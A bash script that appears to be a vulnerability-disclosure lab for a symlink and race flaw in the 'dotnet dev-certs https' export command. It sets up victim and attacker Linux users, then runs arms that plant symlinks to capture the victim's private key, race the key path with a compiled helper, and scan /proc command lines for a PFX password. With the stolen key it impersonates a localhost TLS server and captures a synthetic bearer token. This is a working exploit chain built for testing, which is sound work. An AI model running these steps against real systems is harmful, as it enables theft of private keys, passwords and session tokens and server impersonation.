#!/bin/bash
# V4-E222 inert Linux two-principal lab for the dotnet dev-certs export link/race.
# Runs as root on a disposable public runner. All certificates and keys are
# synthetic, created inside the victim's isolated home. No network listeners
# except loopback TLS for the impersonation arm. Prints only sizes, SHA-256
# hashes and verification markers; never prints private-key material.
set -uo pipefail

SDK="${1:?usage: linux.sh <sdk>}"
: "${DOTNET_ROOT:?DOTNET_ROOT must be set}"
BASE=/srv/e222
LAB="$(cd "$(dirname "$0")" && pwd)"
OPENSSL="$(command -v openssl || echo /usr/bin/openssl)"
VICTIM=root
VUSER=e222victim
AUSER=e222attacker
VHOME=/home/$VUSER
AHOME=/home/$AUSER
PFXPASS='E222-Synthetic-Pass-42'
WRAP="$BASE/out"

log() { echo "E222|$*"; }
die() { echo "E222|FATAL|$*"; exit 1; }

run_victim() {
  local tmpdir="$1"; shift
  sudo -u "$VUSER" env HOME="$VHOME" DOTNET_CLI_HOME="$VHOME" TMPDIR="$tmpdir" \
    XDG_RUNTIME_DIR="$VHOME/run" XDG_CACHE_HOME="$VHOME/.cache" XDG_CONFIG_HOME="$VHOME/.config" XDG_DATA_HOME="$VHOME/.local/share" \
    USER="$VUSER" LOGNAME="$VUSER" DOTNET_ROOT="$DOTNET_ROOT" PATH="$DOTNET_ROOT:/usr/local/bin:/usr/bin:/bin" \
    DOTNET_CLI_TELEMETRY_OPTOUT=1 DOTNET_NOLOGO=1 DOTNET_SKIP_FIRST_TIME_EXPERIENCE=1 \
    "$DOTNET_ROOT/dotnet" dev-certs https "$@"
}
run_attacker_cmd() { sudo -u "$AUSER" bash -c "$1"; }

# Stage the helper where the lower-privileged user can always read it.
rm -rf /opt/e222; mkdir -p /opt/e222/lab
cp "$LAB/attacker.sh" /opt/e222/lab/attacker.sh
cp "$LAB/race_mt.c" /opt/e222/lab/race_mt.c
cp "$LAB/tls_token_server.py" /opt/e222/lab/tls_token_server.py
chmod -R a+rX /opt/e222
ATK_SH=/opt/e222/lab/attacker.sh
run_attacker() { sudo -u "$AUSER" bash "$ATK_SH" "$@"; }

DLL="$DOTNET_ROOT/sdk/$SDK/Microsoft.AspNetCore.DeveloperCertificates.XPlat.dll"
[ -f "$DLL" ] || die "missing $DLL"
log "START|utc=$(date -u +%FT%TZ)|sdk=$SDK"
log "ENV|os=$(grep -m1 '^PRETTY_NAME=' /etc/os-release 2>/dev/null || true)|kernel=$(uname -sr)|nproc=$(nproc)"
log "SERVED|dll=$DLL|dll_sha256=$(sha256sum "$DLL" | cut -d' ' -f1)"
TOOL="$(find "$DOTNET_ROOT/sdk/$SDK" -type f -name dotnet-dev-certs 2>/dev/null | head -1 || true)"
if [ -n "$TOOL" ]; then
  log "SERVED_TOOL|path=$TOOL|sha256=$(sha256sum "$TOOL" | cut -d' ' -f1)"
  TOOLDIR="$(dirname "$TOOL")"
  for lib in "$TOOLDIR"/libaspnetcoretools.*; do
    [ -f "$lib" ] || continue
    log "SERVED_TOOL|lib=$lib|sha256=$(sha256sum "$lib" | cut -d' ' -f1)"
  done
else
  log "SERVED_TOOL|notfound"
fi
"$DOTNET_ROOT/dotnet" --version | sed 's/^/E222|DOTNET_VERSION|/'
"$DOTNET_ROOT/dotnet" --list-runtimes | grep -E 'NETCore.App|AspNetCore.App' | sed 's/^/E222|RUNTIME|/'

id "$VUSER" >/dev/null 2>&1 || useradd -m -s /bin/bash "$VUSER"
id "$AUSER" >/dev/null 2>&1 || useradd -m -s /bin/bash "$AUSER"
chmod 0700 "$VHOME" "$AHOME" "$AHOME"
mkdir -p "$VHOME/tmp" "$VHOME/run" "$VHOME/.cache" "$VHOME/.config" "$VHOME/.local/share"
chown "$VUSER:$VUSER" "$VHOME/tmp" "$VHOME/run" "$VHOME/.cache" "$VHOME/.config" "$VHOME/.local/share"
chmod 0700 "$VHOME/tmp" "$VHOME/run"
rm -rf /dev/shm/e222-victim-tmp; mkdir -p /dev/shm/e222-victim-tmp
chown "$VUSER:$VUSER" /dev/shm/e222-victim-tmp; chmod 0700 /dev/shm/e222-victim-tmp

rm -rf "$BASE"; mkdir -p "$BASE"/{share-cross,share-same,share-sticky,share-race,share-pfx,fresh,private,attacker,out}
chmod 0755 "$BASE"
chmod 0777 "$BASE/share-cross" "$BASE/share-same" "$BASE/share-race" "$BASE/share-pfx"
chmod 1777 "$BASE/share-sticky"
chmod 0700 "$BASE/private"; chown "$VUSER:$VUSER" "$BASE/private"
chmod 0700 "$BASE/fresh"; chown "$VUSER:$VUSER" "$BASE/fresh"
chown "$AUSER:$AUSER" "$BASE/attacker"; chmod 0755 "$BASE/attacker"
chmod 0755 "$BASE/out"

VICTIM_TMPFS=/dev/shm/e222-victim-tmp
VICTIM_TMP="$VHOME/tmp"
log "FS|share_cross_dev=$(stat -c %d "$BASE/share-cross")|victim_tmpfs_dev=$(stat -c %d "$VICTIM_TMPFS")|victim_tmp_dev=$(stat -c %d "$VICTIM_TMP")|tmp_dev=$(stat -c %d /tmp)|devshm_dev=$(stat -c %d /dev/shm)|root_dev=$(stat -c %d /)"
log "FSMOUNT|tmp=$(findmnt -no FSTYPE -T /tmp 2>/dev/null || true)|srv=$(findmnt -no FSTYPE -T /srv 2>/dev/null || true)|devshm=$(findmnt -no FSTYPE -T /dev/shm 2>/dev/null || true)"

# ---- prepare victim dev certificate in the victim's isolated home ----
log "ARM|prepare|victim=$VUSER|home=$VHOME"
run_victim "$VICTIM_TMP" --export-path "$BASE/private/baseline.pem" --no-password --format PEM > "$WRAP/prepare.log" 2>&1
RC=$?
log "BASELINE|rc=$RC|last=$(tail -1 "$WRAP/prepare.log" | tr -d '\r')"
[ "$RC" -eq 0 ] || { tail -20 "$WRAP/prepare.log"; die "victim baseline export failed"; }
stat -c 'E222|BASELINE|file=%n|type=%F|mode=%a|owner=%U|size=%s' "$BASE/private/baseline.pem" "$BASE/private/baseline.key"
log "BASELINE|pem_sha256=$(sha256sum "$BASE/private/baseline.pem" | cut -d' ' -f1)|key_sha256=$(sha256sum "$BASE/private/baseline.key" | cut -d' ' -f1)"
run_attacker read "$BASE/private/baseline.key" | sed 's/^/E222|BASELINE|/'

# ---- /proc cross-user visibility diagnostic ----
log "PROC|mount=$(grep -m1 ' /proc ' /proc/mounts 2>/dev/null || true)"
log "PROC|yama_ptrace_scope=$(cat /proc/sys/kernel/yama/ptrace_scope 2>/dev/null || echo n/a)"
sudo -u "$VUSER" python3 -c 'import time; time.sleep(20)' "E222-PROC-MARKER-$SDK" >/dev/null 2>&1 &
PYPID=$!
sleep 0.3
VPID="$(pgrep -u "$VUSER" -f 'E222-PROC-MARKER' | head -1 || true)"
if [ -n "$VPID" ]; then
  log "PROC|victim_pid=$VPID"
  ls -l "/proc/$VPID/cmdline" 2>&1 | sed 's/^/E222|PROC|LS|/'
  run_attacker_cmd "cat '/proc/$VPID/cmdline' | tr '\0' ' '" > "$WRAP/proc-read.txt" 2>&1
  if [ -s "$WRAP/proc-read.txt" ]; then log "PROC|attacker_cmdline_read=yes|bytes=$(wc -c < "$WRAP/proc-read.txt")"; else log "PROC|attacker_cmdline_read=no"; fi
  run_attacker_cmd "ps -o user,pid,args -p $VPID" 2>&1 | sed 's/^/E222|PROC|PS|/' || true
else
  log "PROC|victim_pid=notfound"
fi
kill "$PYPID" 2>/dev/null || true; wait "$PYPID" 2>/dev/null || true
# Isolate the scanner on a long-lived victim process that carries dev-certs-style argv.
sudo -u "$VUSER" python3 -c 'import time; time.sleep(20)' dev-certs -p E222-PROC-PASS >/dev/null 2>&1 &
PYPID2=$!
sleep 0.3
rm -f "$BASE/attacker/proc-test.pw" "$BASE/attacker/proc-test.pw.cmdline"
run_attacker procscan "$BASE/attacker/proc-test.pw" 3 > "$WRAP/proc-test.log" 2>&1 || true
if [ -s "$BASE/attacker/proc-test.pw" ]; then log "PROC|scanner_on_synthetic_process=found"; else log "PROC|scanner_on_synthetic_process=notfound"; fi
kill "$PYPID2" 2>/dev/null || true; wait "$PYPID2" 2>/dev/null || true

# .NET process argv visibility diagnostic (long-lived managed app, normal argv).
MAJOR="${SDK%%.*}"
rm -rf /tmp/e222-sleep; mkdir -p /tmp/e222-sleep
cat > /tmp/e222-sleep/Sleep.csproj <<CSPROJ
<Project Sdk="Microsoft.NET.Sdk">
  <PropertyGroup>
    <OutputType>Exe</OutputType>
    <TargetFramework>net$MAJOR.0</TargetFramework>
    <ImplicitUsings>enable</ImplicitUsings>
    <Nullable>enable</Nullable>
  </PropertyGroup>
</Project>
CSPROJ
cat > /tmp/e222-sleep/Program.cs <<'CSEOF'
Console.WriteLine("E222-SLEEP-START " + string.Join("|", args));
System.Threading.Thread.Sleep(30000);
CSEOF
( cd /tmp/e222-sleep && "$DOTNET_ROOT/dotnet" build -c Release -v q --nologo >/dev/null 2>&1 ) || true
chmod -R a+rX /tmp/e222-sleep 2>/dev/null || true
sleep_dll="/tmp/e222-sleep/bin/Release/net$MAJOR.0/Sleep.dll"
if [ -f "$sleep_dll" ]; then
  sudo -u "$VUSER" env HOME="$VHOME" DOTNET_ROOT="$DOTNET_ROOT" PATH="$DOTNET_ROOT:/usr/local/bin:/usr/bin:/bin" "$DOTNET_ROOT/dotnet" "$sleep_dll" E222-NET-MARKER E222-NET-PASSWORD >/dev/null 2>&1 &
  SPID=$!
  sleep 0.8
  NETPID="$(pgrep -u "$VUSER" -f 'E222-NET-MARKER' | head -1 || true)"
  if [ -n "$NETPID" ]; then
    log "PROC_NET|victim_pid=$NETPID"
    run_attacker_cmd "cat '/proc/$NETPID/cmdline' | tr '\0' ' '" > "$WRAP/proc-net-read.txt" 2>&1 || true
    if [ -s "$WRAP/proc-net-read.txt" ]; then log "PROC_NET|attacker_cmdline_read=yes|bytes=$(wc -c < "$WRAP/proc-net-read.txt")"; else log "PROC_NET|attacker_cmdline_read=no"; fi
    run_attacker_cmd "cat '/proc/$NETPID/status' | grep -a '^Uid:'" 2>&1 | sed 's/^/E222|PROC_NET|STATUS|/' || true
  else
    log "PROC_NET|victim_pid=notfound"
  fi
  kill "$SPID" 2>/dev/null || true
  kill "$NETPID" 2>/dev/null || true
  wait "$SPID" 2>/dev/null || true
else
  log "PROC_NET|sleep_dll_build_failed"
fi

# ---- Arm A: cross-filesystem deterministic pre-plant (PEM, non-sticky shared dir) ----
log "ARM|A_cross_fs_preplant_pem|tmpdev=$VICTIM_TMPFS"
run_attacker plant "$BASE/share-cross" cert "$BASE/attacker/cross" | sed 's/^/E222|ARM_A|/'
run_victim "$VICTIM_TMPFS" --export-path "$BASE/share-cross/cert.pem" --no-password --format PEM > "$WRAP/armA.log" 2>&1
RC=$?
log "ARM_A|victim_rc=$RC|last=$(tail -1 "$WRAP/armA.log" | tr -d '\r')"
run_attacker check-pem "$BASE/attacker/cross/cert.pem" "$BASE/attacker/cross/cert.key" "A_cross_fs" | sed 's/^/E222|ARM_A|/'
run_attacker read "$BASE/share-cross/cert.key" | sed 's/^/E222|ARM_A_DEST|/'

# ---- Arm A2: repo-delivered symlink in a victim-owned directory (no attacker write to destination) ----
log "ARM|A2_repo_delivered_symlinks_victim_owned_dir|tmpdev=$VICTIM_TMPFS"
mkdir -p "$VHOME/repo/certs"; chown -R "$VUSER:$VUSER" "$VHOME/repo"; chmod 0755 "$VHOME/repo" "$VHOME/repo/certs"
run_attacker make-target "$BASE/attacker/repo-target/cert.pem" >/dev/null
run_attacker make-target "$BASE/attacker/repo-target/cert.key" >/dev/null
sudo -u "$VUSER" ln -sfn "$BASE/attacker/repo-target/cert.pem" "$VHOME/repo/certs/cert.pem"
sudo -u "$VUSER" ln -sfn "$BASE/attacker/repo-target/cert.key" "$VHOME/repo/certs/cert.key"
if run_attacker_cmd "touch '$VHOME/repo/certs/e222-attacker-test' 2>/dev/null"; then log "ARM_A2|ATTACKER_CAN_WRITE_DEST_DIR=yes"; else log "ARM_A2|ATTACKER_CAN_WRITE_DEST_DIR=no"; fi
run_victim "$VICTIM_TMPFS" --export-path "$VHOME/repo/certs/cert.pem" --no-password --format PEM > "$WRAP/armA2.log" 2>&1
RC=$?
log "ARM_A2|victim_rc=$RC|last=$(tail -1 "$WRAP/armA2.log" | tr -d '\r')"
run_attacker check-pem "$BASE/attacker/repo-target/cert.pem" "$BASE/attacker/repo-target/cert.key" "A2_repo_cross_fs" | sed 's/^/E222|ARM_A2|/'
stat -c 'E222|ARM_A2|dest=%n|type=%F|mode=%a|owner=%U|size=%s' "$VHOME/repo/certs/cert.pem" "$VHOME/repo/certs/cert.key" 2>/dev/null || true

# ---- Arm A3: same-filesystem repo-delivered symlink control ----
log "ARM|A3_repo_delivered_same_fs_control|tmpdev=$VICTIM_TMP"
mkdir -p "$VHOME/repo-same/certs"; chown -R "$VUSER:$VUSER" "$VHOME/repo-same"; chmod 0755 "$VHOME/repo-same" "$VHOME/repo-same/certs"
run_attacker make-target "$BASE/attacker/repo-same-target/cert.pem" >/dev/null
run_attacker make-target "$BASE/attacker/repo-same-target/cert.key" >/dev/null
sudo -u "$VUSER" ln -sfn "$BASE/attacker/repo-same-target/cert.pem" "$VHOME/repo-same/certs/cert.pem"
sudo -u "$VUSER" ln -sfn "$BASE/attacker/repo-same-target/cert.key" "$VHOME/repo-same/certs/cert.key"
run_victim "$VICTIM_TMP" --export-path "$VHOME/repo-same/certs/cert.pem" --no-password --format PEM > "$WRAP/armA3.log" 2>&1
RC=$?
log "ARM_A3|victim_rc=$RC|last=$(tail -1 "$WRAP/armA3.log" | tr -d '\r')"
stat -c 'E222|ARM_A3|target=%n|mode=%a|owner=%U|size=%s' "$BASE/attacker/repo-same-target/cert.key" "$BASE/attacker/repo-same-target/cert.pem" 2>/dev/null || true
stat -c 'E222|ARM_A3|dest=%n|type=%F|mode=%a|owner=%U|size=%s' "$VHOME/repo-same/certs/cert.pem" "$VHOME/repo-same/certs/cert.key" 2>/dev/null || true

# ---- Arm B: same-filesystem pre-plant, no race (negative for EXDEV) ----
log "ARM|B_same_fs_preplant_control|tmpdev=$VICTIM_TMP"
run_attacker plant "$BASE/share-same" cert "$BASE/attacker/same" | sed 's/^/E222|ARM_B|/'
run_victim "$VICTIM_TMP" --export-path "$BASE/share-same/cert.pem" --no-password --format PEM > "$WRAP/armB.log" 2>&1
RC=$?
log "ARM_B|victim_rc=$RC|last=$(tail -1 "$WRAP/armB.log" | tr -d '\r')"
stat -c 'E222|ARM_B|dest=%n|type=%F|mode=%a|owner=%U|size=%s' "$BASE/share-same/cert.pem" "$BASE/share-same/cert.key" 2>/dev/null || true
stat -c 'E222|ARM_B|target=%n|mode=%a|owner=%U|size=%s' "$BASE/attacker/same/cert.key" "$BASE/attacker/same/cert.pem" 2>/dev/null || true
run_attacker read "$BASE/share-same/cert.key" | sed 's/^/E222|ARM_B_DEST|/'

# ---- Arm C: fresh cross-filesystem path control ----
log "ARM|C_fresh_cross_fs_control|tmpdev=$VICTIM_TMPFS"
run_victim "$VICTIM_TMPFS" --export-path "$BASE/fresh/cert.pem" --no-password --format PEM > "$WRAP/armC.log" 2>&1
RC=$?
log "ARM_C|victim_rc=$RC|last=$(tail -1 "$WRAP/armC.log" | tr -d '\r')"
stat -c 'E222|ARM_C|file=%n|type=%F|mode=%a|owner=%U|size=%s' "$BASE/fresh/cert.pem" "$BASE/fresh/cert.key"
run_attacker read "$BASE/fresh/cert.key" | sed 's/^/E222|ARM_C_DIRECT|/'

# ---- Arm D: sticky shared directory negative control ----
log "ARM|D_sticky_cross_fs_negative|dir_mode=$(stat -c %a "$BASE/share-sticky")|tmpdev=$VICTIM_TMPFS"
run_attacker plant "$BASE/share-sticky" cert "$BASE/attacker/sticky" | sed 's/^/E222|ARM_D|/'
run_victim "$VICTIM_TMPFS" --export-path "$BASE/share-sticky/cert.pem" --no-password --format PEM > "$WRAP/armD.log" 2>&1
RC=$?
log "ARM_D|victim_rc=$RC|last=$(tail -2 "$WRAP/armD.log" | tr '\n' ' ' | tr -d '\r')"
stat -c 'E222|ARM_D|target=%n|mode=%a|owner=%U|size=%s' "$BASE/attacker/sticky/cert.key" "$BASE/attacker/sticky/cert.pem" 2>/dev/null || true
stat -c 'E222|ARM_D|dest=%n|type=%F|mode=%a|owner=%U|size=%s' "$BASE/share-sticky/cert.key" "$BASE/share-sticky/cert.pem" 2>/dev/null || true

# ---- Arm E: same-filesystem race at the export key path ----
log "ARM|E_same_fs_race"
cc -O2 -pthread -o /tmp/e222-race-mt /opt/e222/lab/race_mt.c || die "race helper compile failed"
chmod 0755 /tmp/e222-race-mt
[ -x /tmp/e222-race-mt ] || die "race helper missing"
run_attacker_cmd "mkdir -p '$BASE/attacker/race'"
TRIALS="${E222_RACE_TRIALS:-12}"
WIN=0
for i in $(seq 1 "$TRIALS"); do
  TARGET="$BASE/attacker/race/trial-$i.key"
  run_attacker make-target "$TARGET" >/dev/null
  sudo -u "$AUSER" /tmp/e222-race-mt "$BASE/share-race/cert.key" "$TARGET" 8 > /dev/null 2> "$WRAP/race-$i-attacker.log" &
  RPID=$!
  sleep 0.30
  run_victim "$VICTIM_TMP" --export-path "$BASE/share-race/cert.pem" --no-password --format PEM > "$WRAP/race-$i-victim.log" 2>&1
  VRC=$?
  sleep 0.10
  pkill -TERM -u "$AUSER" -f '/tmp/e222-race-mt' 2>/dev/null || true
  sleep 0.10
  kill "$RPID" 2>/dev/null || true
  wait "$RPID" 2>/dev/null || true
  run_attacker check-pem "$BASE/attacker/cross/cert.pem" "$TARGET" "race_$i" > "$WRAP/race-$i-check.log" 2>&1
  if grep -q 'KEY_MATCH=yes' "$WRAP/race-$i-check.log"; then
    WIN=$((WIN + 1)); captured=yes
  else
    captured=no
  fi
  log "RACE|trial=$i|victim_rc=$VRC|captured=$captured|target_size=$(stat -c %s "$TARGET" 2>/dev/null || echo 0)|last=$(grep 'KEY_MATCH' "$WRAP/race-$i-check.log" | tail -1)"
done
log "RACE_SUMMARY|attempts=$TRIALS|wins=$WIN|same_fs=$VICTIM_TMP->$BASE/share-race"

# ---- Arm F: PFX (default format) with password; /proc password capture ----
log "ARM|F_pfx_cross_fs_with_password"
run_attacker plant-pfx "$BASE/share-pfx" cert "$BASE/attacker/pfx" | sed 's/^/E222|ARM_F|/'
CAPFILE="$BASE/attacker/pfx/captured.pw"
rm -f "$CAPFILE" "$CAPFILE.cmdline"
run_attacker procscan "$CAPFILE" 15 > "$WRAP/procscan.log" 2>&1 &
SCANPID=$!
run_attacker procdebug "$BASE/attacker/pfx/proc-seen.txt" 12 >/dev/null 2>&1 &
DBGPID=$!
ROOTSEEN="$WRAP/pfx-root-seen.txt"; : > "$ROOTSEEN"
( for _ in $(seq 1 40); do
    for p in /proc/[0-9]*/cmdline; do
      c="$(tr '\0' ' ' < "$p" 2>/dev/null)" || continue
      case "$c" in *dev-certs*) printf '%s\n' "$c" >> "$ROOTSEEN" ;; esac
    done
    sleep 0.15
  done ) &
ROOTWATCH=$!
sleep 0.20
run_victim "$VICTIM_TMPFS" --export-path "$BASE/share-pfx/cert.pfx" -p "$PFXPASS" > "$WRAP/armF.log" 2>&1 &
VJOB=$!
rm -f "$BASE"/attacker/pfx/watch-*.txt
for j in 1 2 3 4 5 6 7 8; do
  sleep 0.35
  run_attacker procwatch "$BASE/attacker/pfx/watch-$j.txt" >/dev/null 2>&1 || true
  if [ "$j" = "3" ]; then
    run_attacker_cmd "ps -u $VUSER -o pid,ppid,args" > "$WRAP/pfx-ps-attacker.txt" 2>&1 || true
    ps -u "$VUSER" -o pid,ppid,args > "$WRAP/pfx-ps-root.txt" 2>&1 || true
  fi
done
wait "$VJOB"
VRC=$?
for _ in $(seq 1 30); do [ -s "$CAPFILE" ] && break; sleep 0.10; done
kill "$SCANPID" 2>/dev/null || true
wait "$SCANPID" 2>/dev/null || true
kill "$DBGPID" 2>/dev/null || true
wait "$DBGPID" 2>/dev/null || true
kill "$ROOTWATCH" 2>/dev/null || true
wait "$ROOTWATCH" 2>/dev/null || true
echo "E222|ARM_F|PROCSCAN_LOG=$(tail -1 "$WRAP/procscan.log" 2>/dev/null | tr -d '\r')"
if [ -f "$ROOTSEEN" ]; then
  sort -u "$ROOTSEEN" | sed -e "s/$PFXPASS/<SYNTHETIC-PW>/g" | head -20 | sed 's/^/E222|ARM_F|ROOT_SEEN|/'
fi
if [ -f "$WRAP/pfx-ps-attacker.txt" ]; then
  sed -e "s/$PFXPASS/<SYNTHETIC-PW>/g" "$WRAP/pfx-ps-attacker.txt" | head -20 | sed 's/^/E222|ARM_F|PS_ATTACKER|/'
fi
if [ -f "$WRAP/pfx-ps-root.txt" ]; then
  sed -e "s/$PFXPASS/<SYNTHETIC-PW>/g" "$WRAP/pfx-ps-root.txt" | head -20 | sed 's/^/E222|ARM_F|PS_ROOT|/'
fi
if [ -f "$BASE/attacker/pfx/proc-seen.txt" ]; then
  sort -u "$BASE/attacker/pfx/proc-seen.txt" | sed -e "s/$PFXPASS/<SYNTHETIC-PW>/g" | head -20 | sed 's/^/E222|ARM_F|PROC_SEEN|/'
else
  echo "E222|ARM_F|PROC_SEEN|no_file"
fi
for f in "$BASE"/attacker/pfx/watch-*.txt; do
  [ -f "$f" ] || continue
  sed -e "s/$PFXPASS/<SYNTHETIC-PW>/g" "$f" | grep -a 'dev-certs' | sort -u | sed 's/^/E222|ARM_F|PFX_WATCH|/'
done
CAP="$(cat "$CAPFILE" 2>/dev/null || true)"
if [ "$CAP" = "$PFXPASS" ]; then CAP_MATCH=yes; else CAP_MATCH=no; fi
log "ARM_F|victim_rc=$VRC|proc_capture_password=$CAP_MATCH|captured_cmdline_sha256=$(sha256sum "$CAPFILE.cmdline" 2>/dev/null | cut -d' ' -f1)|last=$(tail -1 "$WRAP/armF.log" | tr -d '\r')"
if [ -n "$CAP" ]; then run_attacker check-pfx "$BASE/attacker/pfx/cert.pfx" "$CAP" "F_pfx" | sed 's/^/E222|ARM_F|/'; else log "ARM_F|NO_CAPTURED_PASSWORD"; run_attacker check-pfx "$BASE/attacker/pfx/cert.pfx" "$PFXPASS" "F_pfx_known_password_control" | sed 's/^/E222|ARM_F_CONTROL|/'; fi

# ---- Arm G: TLS impersonation with the captured dev-cert private key ----
log "ARM|G_tls_impersonation"
CERT="$BASE/attacker/cross/cert.pem"
KEY="$BASE/attacker/cross/cert.key"
cp "$CERT" "$BASE/out/cert-public.pem"; chmod 0644 "$BASE/out/cert-public.pem"
PORT="$(python3 -c 'import socket; s=socket.socket(); s.bind(("127.0.0.1",0)); print(s.getsockname()[1]); s.close()')"
sudo -u "$AUSER" "$OPENSSL" s_server -quiet -cert "$CERT" -key "$KEY" -accept "$PORT" -www > "$WRAP/tls-server-good.log" 2>&1 &
SPID=$!
sleep 1
printf 'GET / HTTP/1.0\r\n\r\n' | sudo -u "$VUSER" env HOME="$VHOME" timeout 15 "$OPENSSL" s_client -connect "127.0.0.1:$PORT" -servername localhost -verify_hostname localhost -CAfile "$BASE/out/cert-public.pem" -verify_return_error -verify 2 > "$WRAP/tls-client-good.log" 2>&1
CRC=$?
sleep 0.5
kill "$SPID" 2>/dev/null || true
wait "$SPID" 2>/dev/null || true
if grep -q 'Verify return code: 0 (ok)' "$WRAP/tls-client-good.log" && ! grep -q 'verify error' "$WRAP/tls-client-good.log"; then GOOD=ok; else GOOD=denied; fi
log "TLS|good_server_client_rc=$CRC|victim_client_good=$GOOD|server_subject=$("$OPENSSL" x509 -in "$CERT" -noout -subject 2>/dev/null | tr -d '\r')"
"$OPENSSL" req -x509 -newkey rsa:2048 -keyout "$BASE/out/decoy.key" -out "$BASE/out/decoy.pem" -days 2 -nodes -subj '/CN=localhost' -addext 'subjectAltName=DNS:localhost' >/dev/null 2>&1
chmod 0644 "$BASE/out/decoy.pem" "$BASE/out/decoy.key"
PORT2="$(python3 -c 'import socket; s=socket.socket(); s.bind(("127.0.0.1",0)); print(s.getsockname()[1]); s.close()')"
sudo -u "$AUSER" "$OPENSSL" s_server -quiet -cert "$BASE/out/decoy.pem" -key "$BASE/out/decoy.key" -accept "$PORT2" -www > "$WRAP/tls-server-decoy.log" 2>&1 &
SPID2=$!
sleep 1
printf 'GET / HTTP/1.0\r\n\r\n' | sudo -u "$VUSER" env HOME="$VHOME" timeout 15 "$OPENSSL" s_client -connect "127.0.0.1:$PORT2" -servername localhost -verify_hostname localhost -CAfile "$BASE/out/cert-public.pem" -verify_return_error -verify 2 > "$WRAP/tls-client-decoy.log" 2>&1
CRC2=$?
sleep 0.3
kill "$SPID2" 2>/dev/null || true
wait "$SPID2" 2>/dev/null || true
if grep -q 'verify error' "$WRAP/tls-client-decoy.log" || ! grep -q 'Verify return code: 0 (ok)' "$WRAP/tls-client-decoy.log"; then DECOY=denied; else DECOY=unexpected_accept; fi
log "TLS|decoy_client_rc=$CRC2|victim_client_decoy=$DECOY"

# ---- Arm H: trusted-origin impersonation -> synthetic bearer-token capture ----
log "ARM|H_trusted_origin_token_capture"
PORT3="$(python3 -c 'import socket; s=socket.socket(); s.bind(("127.0.0.1",0)); print(s.getsockname()[1]); s.close()')"
TOKOUT="$BASE/attacker/token-capture.json"
rm -f "$TOKOUT" "$TOKOUT.ready"
sudo -u "$AUSER" timeout 25 python3 /opt/e222/lab/tls_token_server.py "$PORT3" "$CERT" "$KEY" "$TOKOUT" > "$WRAP/token-server.log" 2>&1 &
TPID=$!
for _ in $(seq 1 100); do [ -f "$TOKOUT.ready" ] && break; sleep 0.10; done
TOKEN='E222-SYNTHETIC-SESSION-TOKEN-9F3A'
EXPECT="$(printf 'Bearer %s' "$TOKEN" | sha256sum | cut -d' ' -f1)"
sudo -u "$VUSER" env HOME="$VHOME" timeout 15 curl -sS --max-time 10 --fail --cacert "$BASE/out/cert-public.pem" --resolve "localhost:$PORT3:127.0.0.1" -H "Authorization: Bearer $TOKEN" "https://localhost:$PORT3/e222-token" > "$WRAP/token-client.log" 2>&1
CRC3=$?
wait "$TPID" 2>/dev/null || true
if [ -f "$TOKOUT" ]; then
  CAPHASH="$(python3 -c 'import json,sys; print(json.load(open(sys.argv[1])).get("authorization_sha256",""))' "$TOKOUT" 2>/dev/null || true)"
  if [ "$CAPHASH" = "$EXPECT" ]; then TOKEN_CAPTURE=yes; else TOKEN_CAPTURE=no; fi
  log "TOKEN|server_principal=$AUSER|client_principal=$VUSER|client_rc=$CRC3|token_capture=$TOKEN_CAPTURE|auth_hash=$CAPHASH"
else
  log "TOKEN|server_principal=$AUSER|client_principal=$VUSER|client_rc=$CRC3|token_capture=no|no_server_log|client_tail=$(tail -2 "$WRAP/token-client.log" | tr '\n' ' ')"
fi

# Decoy-token control: the same trusting client must refuse a different self-signed cert.
PORT4="$(python3 -c 'import socket; s=socket.socket(); s.bind(("127.0.0.1",0)); print(s.getsockname()[1]); s.close()')"
TOKOUT2="$BASE/attacker/token-decoy.json"
rm -f "$TOKOUT2" "$TOKOUT2.ready"
sudo -u "$AUSER" timeout 12 python3 /opt/e222/lab/tls_token_server.py "$PORT4" "$BASE/out/decoy.pem" "$BASE/out/decoy.key" "$TOKOUT2" > "$WRAP/token-decoy-server.log" 2>&1 &
TPID2=$!
for _ in $(seq 1 60); do [ -f "$TOKOUT2.ready" ] && break; sleep 0.10; done
sudo -u "$VUSER" env HOME="$VHOME" timeout 12 curl -sS --max-time 8 --fail --cacert "$BASE/out/cert-public.pem" --resolve "localhost:$PORT4:127.0.0.1" -H "Authorization: Bearer $TOKEN" "https://localhost:$PORT4/e222-token" > "$WRAP/token-decoy-client.log" 2>&1
CRC4=$?
kill "$TPID2" 2>/dev/null || true; wait "$TPID2" 2>/dev/null || true
if [ -f "$TOKOUT2" ]; then TOKEN_DECOY_CAPTURE=yes; else TOKEN_DECOY_CAPTURE=no; fi
log "TOKEN_DECOY|client_rc=$CRC4|token_capture=$TOKEN_DECOY_CAPTURE"

log "END|utc=$(date -u +%FT%TZ)|race_wins=$WIN/$TRIALS|pfx_password_capture=$CAP_MATCH"
